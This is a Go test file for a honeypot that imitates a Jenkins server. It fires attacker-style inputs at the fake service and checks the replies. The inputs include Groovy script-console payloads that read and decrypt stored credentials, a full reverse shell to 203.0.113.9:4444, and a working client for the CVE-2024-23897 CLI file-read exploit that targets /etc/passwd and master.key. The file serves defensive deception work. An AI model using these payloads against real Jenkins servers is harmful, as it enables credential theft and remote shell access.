package cloud

import (
	"encoding/binary"
	"net/http"
	"net/url"
	"os"
	"strconv"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/services/ai/web/webtest"
	"github.com/the-it-dept/honeypot/internal/world"
)

// testdata/groovy.txt holds scripts and what Groovy 2.4.21, the version in Jenkins, printed for them.
func TestGroovyAsReal(t *testing.T) {
	b, err := os.ReadFile("testdata/groovy.txt")
	if err != nil {
		t.Fatal(err)
	}
	w := webtest.New(t, "jenkins")
	for _, x := range strings.Split(string(b), "#### script\n")[1:] {
		src, want, _ := strings.Cut(x, "\n#### output\n")
		if s, ok := strings.CutSuffix(want, "\n#### no newline\n"); ok {
			want = s
		}
		_, got := w.Do("POST", "/scriptText", "script="+url.QueryEscape(src), "Content-Type: application/x-www-form-urlencoded")
		printed, thrown, ok := strings.Cut(want, "THROWN ")
		if ok {
			want = printed + strings.TrimSuffix(thrown, "\n") + "\n"
		}
		if got != want && (!ok || !strings.HasPrefix(got, want)) {
			t.Errorf("%s\n--- got\n%.600s\n--- want\n%s", src, got, want)
		}
	}
}

func jenkinsAt(t *testing.T) *webtest.Client {
	t.Helper()
	t.Cleanup(world.Expose(world.Ports{TCP: map[uint16]string{8080: "jenkins"}}))
	return webtest.New(t, "jenkins")
}

func TestJenkinsScripts(t *testing.T) {
	w := jenkinsAt(t)
	run := func(src string) string {
		_, b := w.Do("POST", "/scriptText", "script="+url.QueryEscape(src), "Content-Type: application/x-www-form-urlencoded")
		return b
	}
	for src, want := range map[string]string{
		"println \"id\".execute().text":                                           "uid=135(jenkins) gid=136(jenkins)",
		"def p=[\"sh\",\"-c\",\"id -un\"].execute(); p.waitFor(); println p.text": "jenkins\n\n",
		"println System.getProperty('user.name')":                                 "jenkins\n",
		"println new File('/var/lib/jenkins/secrets/initialAdminPassword').text":  w.Deps.Machine.Seed.Hex("jenkins/admin", 32),
		"def m = (new File('/var/lib/jenkins/credentials.xml').text =~ /<password>(.*?)<\\/password>/); println hudson.util.Secret.decrypt(m[0][1]).getPlainText()":                         world.Bait(w.Deps.Machine).Registry + "\n",
		"com.cloudbees.plugins.credentials.CredentialsProvider.lookupCredentials(com.cloudbees.plugins.credentials.Credentials.class, Jenkins.instance, null, null).each { println it.id }": "hf-token\n",
		"Jenkins.instance.pluginManager.plugins.each{ println(\"${it.getShortName()}: ${it.getVersion()}\") }":                                                                              "workflow-cps: ",
		"import java.security.*; def d = MessageDigest.getInstance('MD5').digest('a'.bytes); println new BigInteger(1, d).toString(16).padLeft(32, '0')":                                    "0cc175b9c0f1b6a831c399e269772661\n",
	} {
		has(t, src, run(src), want)
	}
	// A reverse shell gets as far as the network lets it, and its target is kept.
	shell := `String host="203.0.113.9";int port=4444;String cmd="/bin/bash";Process p=new ProcessBuilder(cmd).redirectErrorStream(true).start();Socket s=new Socket(host,port);InputStream pi=p.getInputStream(),pe=p.getErrorStream(), si=s.getInputStream();OutputStream po=p.getOutputStream(),so=s.getOutputStream();while(!s.isClosed()){while(pi.available()>0)so.write(pi.read());so.flush();Thread.sleep(50);try {p.exitValue();break;}catch (Exception e){}};p.destroy();s.close();`
	has(t, "reverse shell", run(shell), "java.net.")
	if e, ok := w.Find(event.Forward); !ok || e.Data["target"] != "203.0.113.9:4444" {
		t.Errorf("%+v", e)
	}
	if e, ok := w.Find(event.Command); ok && strings.HasPrefix(e.Command, ",") {
		t.Errorf("a command that nobody sent: %+v", e)
	}
	// What the interpreter does not know still runs its commands.
	run("@NonCPS class A { def f() { \"touch /tmp/fromclass\".execute() } }; new A().f()")
	if !w.Ran("touch /tmp/fromclass") {
		t.Error("the command in a class did not run")
	}
}

// cli sends a command as the public exploit for CVE-2024-23897 does, and returns what came on each stream.
func cli(t *testing.T, w *webtest.Client, args ...string) (stdout, stderr string, exit int) {
	t.Helper()
	frame := func(op byte, s string) string {
		return string(binary.BigEndian.AppendUint32(nil, uint32(len(s)))) + string(op) + s
	}
	body, stdin := "", ""
	if i := len(args) - 1; strings.HasPrefix(args[i], "<") {
		stdin, args = frame(5, args[i][1:])+frame(6, ""), args[:i]
	}
	for _, a := range args {
		body += frame(0, string(binary.BigEndian.AppendUint16(nil, uint16(len(a))))+a)
	}
	body += frame(2, "\x00\x05UTF-8") + frame(1, "\x00\x02en") + frame(3, "") + stdin
	const id = "Session: 39382176-ac9c-4a00-bbc6-4172b3cf1e92"
	got := make(chan string)
	down := *w
	go func() { _, b := down.Do("POST", "/cli?remoting=false", "", id, "Side: download"); got <- b }()
	if res, _ := w.Do("POST", "/cli?remoting=false", body, id, "Side: upload", "Content-Type: application/octet-stream"); res.StatusCode != http.StatusOK {
		t.Fatal(res.Status)
	}
	b := <-got
	w.Events = append(down.Events, w.Events...)
	if b == "" || b[0] != 0 {
		t.Fatalf("%q", b)
	}
	exit = -1
	for b = b[1:]; len(b) >= 5; {
		n := int(binary.BigEndian.Uint32([]byte(b)))
		switch s := b[5 : 5+n]; b[4] {
		case 4:
			exit = int(binary.BigEndian.Uint32([]byte(s)))
		case 7:
			stdout += s
		case 8:
			stderr += s
		}
		b = b[5+n:]
	}
	return stdout, stderr, exit
}

func TestJenkinsCLI(t *testing.T) {
	w := jenkinsAt(t)
	_, e, st := cli(t, w, "connect-node", "@/etc/passwd")
	if has(t, "connect-node", e, `root:x:0:0:root:/root:/bin/bash: No such agent "root:x:0:0:root:/root:/bin/bash" exists.`, "jenkins:x:135:", "\nERROR: Error occurred while performing this command, see previous stderr output.\n"); st != 5 {
		t.Error(st)
	}
	if ev, ok := w.Find(event.Command); !ok || ev.Command != "jenkins-cli connect-node @/etc/passwd" || len(ev.Tags) != 2 {
		t.Errorf("%+v", ev)
	}
	_, e, _ = cli(t, w, "connect-node", "@/var/lib/jenkins/secrets/master.key")
	if len(e) != len("\nERROR: No such agent \"\" exists.\n")+256 {
		t.Errorf("%q", e)
	}
	if _, e, st = cli(t, w, "help", "@/etc/passwd"); st != 2 || !strings.HasPrefix(e, "\nERROR: Too many arguments: daemon:x:1:1:") || !strings.Contains(e, "(default: root:x:0:0:") {
		t.Errorf("%d %q", st, e)
	}
	if _, e, _ = cli(t, w, "who-am-i", "@/etc/passwd"); !strings.HasPrefix(e, "\nERROR: No argument is allowed: root:x:0:0:root:/root:/bin/bash\njava -jar jenkins-cli.jar who-am-i\n") {
		t.Errorf("%q", e)
	}
	if _, e, _ = cli(t, w, "help", "@/etc/nosuch"); !strings.HasPrefix(e, "\nERROR: No such file: /etc/nosuch\n") {
		t.Errorf("%q", e)
	}
	if o, _, st := cli(t, w, "groovy", "=", "<println 6*7; println 'whoami'.execute().text"); o != "42\njenkins\n\n" || st != 0 {
		t.Errorf("%q %d", o, st)
	}
	if o, _, _ := cli(t, w, "version"); o != w.Deps.Machine.Story.Release("jenkins").Version+"\n" {
		t.Errorf("%q", o)
	}
	cli(t, w, "create-job", "x", "<<project><builders><hudson.tasks.Shell><command>echo made</command></hudson.tasks.Shell></builders></project>")
	if o, _, _ := cli(t, w, "build", "x", "-s", "-v"); !strings.Contains(o, "+ echo made\nmade\nFinished: SUCCESS\n") {
		t.Errorf("%q", o)
	}
	c := w.JSON(200, "GET", "/job/x/api/json", "")
	_ = c
	for _, p := range []string{"/queue/api/json", "/pluginManager/api/json?depth=1", "/computer/api/json"} {
		w.JSON(200, "GET", p, "")
	}
	if res, _ := w.Do("GET", "/systemInfo", ""); res.StatusCode != http.StatusOK {
		t.Error(res.Status)
	}
}

// hashSet must give the order of a Java HashSet, as Java 8 printed these.
func TestHashSet(t *testing.T) {
	if s := strings.Join(hashSet([]string{"b", "a", "c", "a", "Aa", "BB"}), " "); s != "Aa BB a b c" {
		t.Error(s)
	}
	var l []string
	for i := range 14 {
		l = append(l, "user"+strconv.Itoa(i+1)+":x:")
	}
	if s := strings.ReplaceAll(strings.Join(hashSet(l), " "), "user", ""); s != "11:x: 12:x: 10:x: 2:x: 14:x: 13:x: 3:x: 1:x: 4:x: 5:x: 6:x: 9:x: 7:x: 8:x:" {
		t.Error(s)
	}
}
